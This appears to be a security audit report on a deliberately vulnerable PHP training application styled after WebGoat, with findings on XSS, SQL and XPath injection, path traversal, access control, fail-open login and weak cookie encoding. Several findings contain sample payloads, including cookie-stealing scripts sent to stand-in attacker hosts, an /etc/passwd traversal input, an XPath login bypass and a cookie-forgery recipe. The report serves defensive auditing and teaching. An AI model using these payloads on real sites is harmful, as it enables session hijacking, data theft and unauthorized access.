
## challenges/single/AccessControlMatrix/index.php

### [HIGH] Reflected XSS in user and resource output
- **File**: `challenges/single/AccessControlMatrix/index.php:73-74`
- **CWE**: CWE-79
- **Evidence**:
```php
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
```
- **Explanation**: Both `$_POST['user']` (interpolated directly) and `$resource` (assigned unfiltered from `$_POST['resource']` at line 69) are concatenated into an HTML string that is appended to `$this->htmlContent` (line 87) and rendered to the victim's browser without any HTML-escaping or output encoding. An attacker can submit a `user` or `resource` value such as `<script>document.location='//evil.example/?c='+document.cookie</script>` (or an `<img src=x onerror=...>` payload) and, when the resulting page is viewed (e.g., via a crafted link/POST the victim is tricked into submitting), the injected JavaScript executes in the context of the application session, allowing session hijacking, credential theft, or unauthorized actions on behalf of the victim. The value should be escaped with `htmlspecialchars()` before being embedded in the HTML output.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Broken access control – delete action lacks server-side authorization check
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91-105`
- **CWE**: CWE-285
- **Evidence**:
```
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {

        $loggedInUserRole = $this->getRole($loggedUser);
        if ($loggedInUserRole == "employee") {
            $this->setCompleted(true);
        }

        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The "Delete" action is authorized only by the client-side UI: the Delete button is rendered exclusively for the `admin` role (line 191-197), but the server-side handler never verifies that the logged-in user has the admin role. Any authenticated user (e.g., an `employee` or `manager`) can send a POST request with `action=Delete` and `user=<any id>` to delete arbitrary user records. The only server-side check is that a user cannot delete their own ID, which is trivially bypassed since the session stores the username while `$_POST['user']` is the numeric user id (they never match, so even self-deletion prevention fails). Impact: full unauthorized destruction of user data (privilege escalation from employee to admin-level destructive action).

### [HIGH] IDOR – unauthorized viewing of sensitive user data
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87-89, 202-243`
- **CWE**: CWE-639
- **Evidence**:
```
} elseif ($_POST['action'] == "View") {
    $this->showScreen3();
    return true;
}
```
```
private function showScreen3()
{

    $userDetails = $this->getUsers($_POST['user']);
    ...
                    <th>Salary</th>
                    <td>$userDetails[salary]</td>
    ...
                    <th>Credit Card</th>
                    <td>$userDetails[cc_no]</td>
```
- **Explanation**: `showScreen3()` fetches and renders the profile of whatever user id is supplied in `$_POST['user']` without any check that the requesting session is authorized to view that record. The UI restricts `employee` accounts to viewing only their own record (line 168-170), but any logged-in user can tamper the POST parameter to enumerate all ids and retrieve other users' salary, address, phone number and full credit card number. Impact: horizontal privilege escalation leading to disclosure of PII and payment-card data.

### [MEDIUM] Hardcoded plaintext credentials in source code
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:305-322`
- **CWE**: CWE-798
- **Evidence**:
```
"INSERT INTO ".self::TABLE_NAME.
"(role, first_name, last_name, password, street, city, phone, salary, cc_no, cc_limit) values
('employee', 'Larry', 'Stooge', 'larry', '9175 Guilford Rd',
...
('admin', 'John', 'Wayne', 'john', '129 Third St',
'New York, NY', '610-213-1134', '200000', '4437334565679921', '30000')"
```
- **Explanation**: Login passwords (including for the `admin` account) are hardcoded in the source and stored in plaintext in the database (see also `validateLogin()` at line 265, which compares the raw password). Anyone with source access or read access to the table obtains working admin credentials, and the plaintext storage defeats any password-hashing control. Impact: trivial authentication bypass as admin if source or DB is exposed.

### [LOW] Plaintext storage of credit card numbers
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:302, 235-237`
- **CWE**: CWE-312
- **Evidence**:
```
cc_no varchar(20),
```
```
    <th>Credit Card</th>
    <td>$userDetails[cc_no]</td>
```
- **Explanation**: Full primary account numbers (e.g., `2578546969853547`) are stored unencrypted in the database and rendered in the UI without masking. A database compromise or the IDOR in the View action exposes full card numbers. Impact: disclosure of payment card data (PCI-DSS violation).

### [LOW] Reflected/stored XSS via unescaped user data in HTML output
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:129, 161, 181, 207-243`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "<option value='$user[id]'>$user[first_name] $user[last_name] ($user[role])</option>";
```
```
<h4 style="display:inline">Welcome '.$currentUserDetails["first_name"].'</h4>
```
- **Explanation**: Database fields (`first_name`, `last_name`, `role`, street, etc.) are interpolated into HTML without `htmlspecialchars()` or equivalent encoding, and are also interpolated into unquoted/quoted attribute contexts. If any of these fields can be attacker-controlled (e.g., via another component that writes to the table, or by an admin creating a user), arbitrary JavaScript executes in the context of other users viewing the page. Because the data round-trips through the database, this constitutes stored XSS, not just reflected.

## challenges/single/FailOpenAuthentication/index.php

### [HIGH] Authentication fails open when an exception occurs during credential check
- **File**: `challenges/single/FailOpenAuthentication/index.php:76-91`
- **CWE**: CWE-288 (Authentication Bypass) / CWE-754 (Improper Check of Unusual Conditions)
- **Evidence**:
```
$this->saveSessionData(self::SESSION_NAME, $_POST['username']);

try {
    if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
        // Login successful using valid credentials
        // Do nothing
    } else {
        // Login not successful. Delete the session, show the message
        $this->deleteSessionData(self::SESSION_NAME);
        $this->addErrorMessage("Invalid username or password");
    }
} catch (\Exception $e) {
    // Because of the exception session
    // is not deleted and Login in successful
    $this->setCompleted(true);
}
```
- **Explanation**: The session data is saved *before* the credentials are validated (line 76). The session is only deleted on the explicit "login failed" branch. If the credential check at line 79 throws an exception (e.g., by omitting the `password` parameter entirely, causing an undefined-index/error, or by supplying malformed input), the `catch` block swallows the failure and the previously saved session is left intact. Subsequently, line 99 (`$this->getSessionData(self::SESSION_NAME)`) finds a valid session and treats the attacker as authenticated via `showWelcomeMessage()`, without any password having been verified. An attacker logs in by sending only `username=attacker&submit=1` (no `password` parameter), bypassing authentication entirely.

### [MEDIUM] Reflected/stored XSS via unauthenticated, unescaped username output
- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79 (Cross-site Scripting)
- **Evidence**:
```
$this->htmlContent .= "<h4>Welcome $username.</h4><br>
<form method='POST'><input type='submit' name='logout' value='Logout' class='btn btn-default'></form>";
```
- **Explanation**: `$username` originates directly from user input at line 76 (`$this->saveSessionData(self::SESSION_NAME, $_POST['username'])`) and is echoed into the HTML response without `htmlspecialchars()` or any other encoding. Because of the fail-open flaw above, an attacker does not even need valid credentials to reach this code path: submitting `username=<script>alert(document.cookie)</script>` (with the parameter manipulation that triggers the exception path) stores the payload in the session and renders it in the page, executing arbitrary JavaScript in the victim's browser.

## challenges/single/ForcedBrowsing/index.php

### [MEDIUM] Broken Access Control — Unauthenticated Forced Browsing to Sensitive Config Page
- **File**: `challenges/single/ForcedBrowsing/index.php:64`
- **CWE**: CWE-285 (Improper Authorization) / CWE-425 (Missing Authorization on Direct Object Reference)
- **Evidence**:
```php
if (preg_match("#/conf$#", $_REQUEST['__r'])) {
    $this->setCompleted(true);
    $this->showConfig();
}
```
```
$this->htmlContent .= "<h4>Welcome to the configuration page. You can reset the admin password</h4>";
```
- **Explanation**: The "configuration page" (which advertises the ability to reset the admin password) is exposed simply by requesting a URL ending in `/conf`. There is no authentication or authorization check of any kind before `showConfig()` is invoked — any unauthenticated user who guesses or discovers the predictable URL gains access to a password-reset capability. An attacker exploits this by directly browsing to e.g. `/lessons/ForcedBrowsing/conf` without logging in, resulting in unauthorized administrative access. **Note**: this is an intentional, deliberately insecure teaching application (a WebGoat-style "Forced Browsing" lesson — see the hints at lines 56–60), so the finding is by design; it is reported here only because the code shown does exhibit the access-control flaw the lesson demonstrates.

## challenges/single/ForgotPassword/index.php

### [MEDIUM] Hardcoded plaintext credentials in source code
- **File**: `challenges/single/ForgotPassword/index.php:32-34`
- **CWE**: CWE-798
- **Evidence**:
```php
    const USERNAME = "admin";
    const FAV_COLOR = "green";
    const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: The "admin" user's password is stored as a plaintext constant in the source code. Anyone with access to the source (e.g., a public repository, a leaked backup, or another vulnerability that enables source disclosure) learns valid credentials for the admin account, bypassing the password-recovery control entirely. Additionally, the recovered password is echoed back to the client (`index.php:81`), meaning the secret is transmitted in the HTTP response body and may be cached by browsers/proxies. Credentials should be stored salted and hashed (e.g., `password_hash()`) and never embedded in or revealed by application code.

### [LOW] No brute-force protection on password recovery endpoint
- **File**: `challenges/single/ForgotPassword/index.php:71-86`
- **CWE**: CWE-307
- **Evidence**:
```php
        if (isset($_POST['submit'])) {

            if ($_POST['username'] == self::USERNAME && $_POST['color'] == self::FAV_COLOR) {
                // If the submission is correct
                $this->setCompleted(true);
```
- **Explanation**: The password-recovery check accepts an unbounded number of guesses with no lockout, CAPTCHA, or rate limiting, and the secret ("favorite color") has an extremely small keyspace. An attacker can script repeated POST requests to enumerate valid usernames (the failure message does not distinguish unknown users) and brute-force the recovery answer, after which the account password is disclosed in the response. Any real password-recovery flow must enforce throttling/lockout and never reveal the actual password to the client.

## challenges/single/HTTPOnly/index.php

_No vulnerabilities found._

## challenges/single/HiddenFields/index.php

### [HIGH] Price parameter tampering via client-controlled hidden field
- **File**: `challenges/single/HiddenFields/index.php:65`
- **CWE**: CWE-471 (Modification of Assumed-Immutable Data (MAID)) / CWE-602
- **Evidence**:
```
$amountCharged = $_POST['quantity'] * $_POST['price'];

if ($_POST['price'] < 3000) {
    $this->setCompleted(true);
}
```
- **Explanation**: The unit price is transmitted from the client (in a hidden HTML form field, as the lesson hints state: *"This application is using hidden fields to transmit price information to the server"*) and is used verbatim on the server to compute the amount charged. Hidden fields are fully attacker-controllable — a user can intercept the POST request with a proxy (e.g., Burp Suite) and change `price` to any value (including 0 or a negative number, since no validation is performed) or tamper with `quantity`. The server then charges the attacker-controlled total to the credit card. This is a classic price-integrity/e-commerce business-logic flaw: the correct fix is to derive the price server-side from a trusted source (product catalog keyed by product ID), never from client-supplied data.

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected XSS via unescaped user input in HTML output
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$userName = urldecode($_POST['username']);

if (strpos($userName, "\n") !== false) {   // If the submission is correct
    $this->setCompleted(true);
    $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
}
$this->htmlContent .= " $userName";
```
- **Explanation**: The attacker-controlled `$_POST['username']` value is URL-decoded and then concatenated directly into `$this->htmlContent`, which is rendered as HTML. No output encoding (`htmlspecialchars`) or sanitization is applied, and only `"\n"` is replaced with `<br>`. An attacker can submit a username such as `<script>alert(document.cookie)</script>` (or an `<img src=x onerror=...>` payload, URL-encoded), and it will be executed in the browser of anyone viewing the lesson page's rendered log output. Since the injected content is displayed as part of a spoofable "log entry," a crafted payload like `Smith%0d%0a<script>...</script>` would be reflected and executed, enabling session hijacking, credential theft, or defacement of the rendered log view for other users.

## challenges/single/NumericSQLInjection/index.php

### [HIGH] SQL Injection via concatenated POST parameter
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```php
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: `getWeatherInfo()` is called at line 106 with the raw, user-controlled value `$_POST['station']`, which is concatenated directly into the SQL statement without parameterization or input validation. An attacker can submit arbitrary SQL as the `station` POST parameter (e.g. `101 OR 1=1`, or UNION/stacked queries depending on the `\jf::SQL` wrapper), reading or manipulating data from the `lesson_NumericSQLInjection_weather` table and potentially the rest of the database reachable by the DB user. Impact includes unauthorized data disclosure and possible data modification.

### [MEDIUM] Reflected XSS via unescaped POST parameter output
- **File**: `challenges/single/NumericSQLInjection/index.php:88-89`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<div class='alert alert-warning'>
    SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The raw value of `$_POST['station']` is interpolated directly into the HTML response without `htmlspecialchars()` or any output encoding. An attacker can craft a POST request (or a link/form that triggers it, e.g. via auto-submitting form from another site) with `station` containing `<script>...</script>` or an event handler payload. The injected JavaScript executes in the victim's browser in the context of the application session, enabling session/cookie theft and actions on behalf of the victim (this application tracks lesson/user state, so session context exists).

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Arbitrary File Read via Path Traversal
- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```php
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    // Add pre tags so that file is displayed in actual format
    $this->htmlContent .= "$fileName<pre>";
    $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The `file` POST parameter is concatenated directly onto the allowed directory with no normalization, canonicalization, or allowlist check. An attacker can submit `file=../../../../etc/passwd` (or on Windows `..\..\..\windows\win.ini`) to read arbitrary files readable by the web server user, bypassing the intended directory restriction. Additionally, `file_get_contents()` accepts PHP stream wrappers, so a value such as `php://filter/convert.base64-encode/resource=index.php` (which passes `file_exists()` in many PHP configurations) allows reading the application's own source code and any hardcoded credentials. Impact: full disclosure of sensitive files, including configuration files with secrets.

### [MEDIUM] Reflected XSS via Unescaped Filename Output
- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "$fileName<pre>";
```
- **Explanation**: The attacker-controlled `$_POST['file']` value is echoed back into the HTML page without `htmlspecialchars()` (or any other encoding). A request with `file=<script>document.location='https://attacker/?c='+document.cookie</script>` results in injected script executing in the victim's browser when the response is rendered, enabling session hijacking or credential theft. The same unescaped value is also used to build the `<option>` list at line 77 (`$file` comes from `scandir()`, so that instance is not attacker-controlled in practice, but line 91 directly reflects user input).

## challenges/single/SessionFixation/index.php

### [HIGH] Stored XSS via unescaped user-supplied email content
- **File**: `challenges/single/SessionFixation/index.php:148` (input saved at line 79)
- **CWE**: CWE-79
- **Evidence**:
```
// Line 79 – attacker-controlled content stored without sanitization:
$this->saveSessionData(self::SESSION_STAGE1, $_POST['content']); //Save the email contents

// Line 148 – stored content echoed into the page without escaping:
$this->htmlContent .= $emailContent;
```
- **Explanation**: The only validation applied to `$_POST['content']` is a `strpos()` check for the substring `?SID=` (line 76). Any payload containing that substring is accepted and persisted in the session, then rendered verbatim as HTML on the Stage 2 page. An attacker can submit content such as `<script>document.location='?SID='+document.cookie</script>?SID=` and every subsequent render of Stage 2 for that session executes attacker-controlled JavaScript in the victim's browser, allowing session hijacking or actions in the context of the application. The content should be escaped with `htmlspecialchars()` before being echoed (or rendered only inside a sandboxed text context).

### [MEDIUM] Reflected XSS via attacker-controlled `HTTP_HOST` / `REQUEST_URI` in HTML attribute
- **File**: `challenges/single/SessionFixation/index.php:126`
- **CWE**: CWE-79
- **Evidence**:
```
$anchorWithURL = "<a href='//$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]'";
```
- **Explanation**: Both `$_SERVER['HTTP_HOST']` (attacker-controlled via the `Host` request header) and `$_SERVER['REQUEST_URI']` (attacker-controlled via the URL path/query) are interpolated directly into a single-quoted HTML attribute without encoding. A crafted link such as `?x='onmouseover='alert(1)` or a request with a malicious `Host:` header causes the attribute to be broken out of, injecting arbitrary HTML/JavaScript into the page. Since `REQUEST_URI` is fully attacker-chosen, a victim clicking a crafted link to the lesson page executes the injected script. `htmlspecialchars(..., ENT_QUOTES)` should be used when embedding these values in HTML.

### [LOW] Hardcoded credentials
- **File**: `challenges/single/SessionFixation/index.php:34-35`
- **CWE**: CWE-798
- **Evidence**:
```
const USERNAME = "Jane";
const PASSWORD = "tarzan";
```
- **Explanation**: Valid login credentials are hardcoded in source code, making them visible to anyone with repository access and impossible to rotate without a code change. The comparison at line 89 (`$_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD`) is also not constant-time, permitting trivial timing-based or brute-force credential recovery if this code were reused for a real authentication path. Credentials should be stored out of source (e.g., hashed and in configuration/secrets management).

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Weak custom encoding of authentication cookie allows cookie forgery
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:131-138`
- **CWE**: CWE-327
- **Evidence**:
```php
private function encode($string)
{
    for ($i = 0; $i < strlen($string); $i++) {
        $string[$i] = chr(ord($string[$i]) + 1);
    }

    return strrev($string);
}
```
- **Explanation**: The authentication cookie value is "protected" only by a Caesar cipher (each character incremented by one) followed by a string reversal, then the server authenticates sessions solely by comparing `$_COOKIE[self::AUTH_COOKIE]` against these trivially reversible values (lines 89–99). There is no secret key, MAC, or server-side session state. An attacker who knows the scheme can forge a valid cookie for any user offline: e.g., for `alice`, reverse the string `"alice12345"`, decrement each character by one — or equivalently, take `"alice12345"`, increment each char by one and reverse it — yielding a cookie that grants full access as `alice` (and completes the lesson) without ever knowing a password. Any user account, including accounts not exposed via login, can be impersonated.

### [LOW] Hardcoded credentials and static salt
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:32-35`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME1 = "webgoat";
const USERNAME2 = "owasp";
const USERNAME3 = "alice";
const SALT = "12345";
```
- **Explanation**: The usernames used for authentication and the "salt" are hardcoded constants in source code (and the password equals the username, lines 71/74). Anyone with access to the source can read the credentials and compute the valid cookie value (`USERNAME . SALT` passed through `encode()`), enabling direct authentication bypass. The salt also provides no per-user or per-deployment uniqueness, making the derived cookie value identical across installations.

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath Injection in login query
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: User-supplied `$_POST['username']` and `$_POST['pass']` are interpolated directly into an XPath expression without any escaping or use of parameterized queries (e.g., `xpath()` with bound variables via `XMLReader`/`DOMXPath::evaluate` with `sprintf`-escaped values, or `XPathExpression` binding). An attacker can submit `username = ' or ''='` (leaving the password arbitrary) to break out of the string literal and make the predicate universally true, e.g.:

  `loginID='' or ''='` → `/employees/employee[loginID='' or ''=' and passwd='...']` matches every `<employee>` node.

  Impact: authentication bypass (the check at line 76 marks the lesson complete when more than one employee matches), and disclosure of all employee records — login IDs, account numbers, and salaries — which are rendered directly into the response at lines 81–88. Boolean-based XPath blind injection is also possible to exfiltrate arbitrary node data character-by-character if the result set is restricted.

## challenges/single/XSS1/index.php

### [HIGH] Reflected XSS via unsanitized `pin` parameter echoed into HTML
- **File**: `challenges/single/XSS1/index.php:68-72`
- **CWE**: CWE-79
- **Evidence**:
```php
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
```
- **Explanation**: The user-supplied `$_POST['pin']` value is interpolated directly into the HTML response without any output encoding (`htmlspecialchars`) or context-aware escaping. An attacker can submit a `pin` value such as `<script>document.location='http://evil.example/?c='+document.cookie</script>` and have arbitrary JavaScript execute in the browser of any user who submits the form (e.g., via a crafted auto-submitting page or a link that triggers a POST). Because the script runs in the application's origin, the attacker can steal session cookies, perform actions as the victim, and manipulate the page (the lesson hints even reference disclosing the JSESSIONID cookie). Note: while this file is a deliberately vulnerable training lesson, the reflected XSS is a real, exploitable injection point in the code as written.

Additionally, note that line 79–81 marks the lesson as completed solely based on a client-controllable POST parameter (`$_POST['success']`), which is a trivially forgeable client-side trust issue — though in this challenge context it is intentional design rather than a security boundary.

## challenges/single/XSS2/index.php

### [HIGH] Stored Cross-Site Scripting (XSS)
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```
        $allMessages = $this->getMessages();
        if ($allMessages) {     //If there are some messages
            foreach ($allMessages as $message) {
                $this->htmlContent .= "<li>$message[message]</li>";
            }
        }
```
- **Explanation**: User-supplied messages are persisted via `addMessage()` (line 65/111) without any validation or sanitization, and later rendered directly into the HTML response at line 78 with no output encoding (no `htmlspecialchars`/`htmlentities`). An attacker can submit a message such as `<script>document.location='//attacker.example/?c='+document.cookie</script>`, which is stored in the database and then executed in the browser of every user who views the lesson page — a classic stored XSS leading to session hijacking, credential theft, or defacement. This is the intentional lesson vulnerability (the lesson is titled "XSS 2 (Stored)"), but the code as written is genuinely exploitable. Fix by encoding on output: `$this->htmlContent .= "<li>" . htmlspecialchars($message['message'], ENT_QUOTES, 'UTF-8') . "</li>";`.

## challenges/single/XSS3/index.php

### [HIGH] Reflected XSS via unescaped user-supplied message
- **File**: `challenges/single/XSS3/index.php:61-63`
- **CWE**: CWE-79
- **Evidence**:
```
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
- **Explanation**: The raw value of `$_POST['message']` is passed to `addMessage()` without any output encoding or sanitization. Unless `BaseLesson::addMessage()` applies `htmlspecialchars()` on output (which the DOM-XSS framing of this lesson suggests it does not — the lesson's own hint states the page is rendered without escaping), attacker-controlled HTML/JavaScript is embedded in the generated page. An attacker can craft a POST request (or a link/form auto-submitted from another site) with a message such as `<script>document.location='http://evil.com/?c='+document.cookie</script>` and have it execute in the browser of any user who views the lesson page, enabling session cookie theft, credential harvesting, or client-side action forging under the victim's session. Impact is high because the injection point is server-rendered and persists in the rendered page for any visitor who triggers the request.
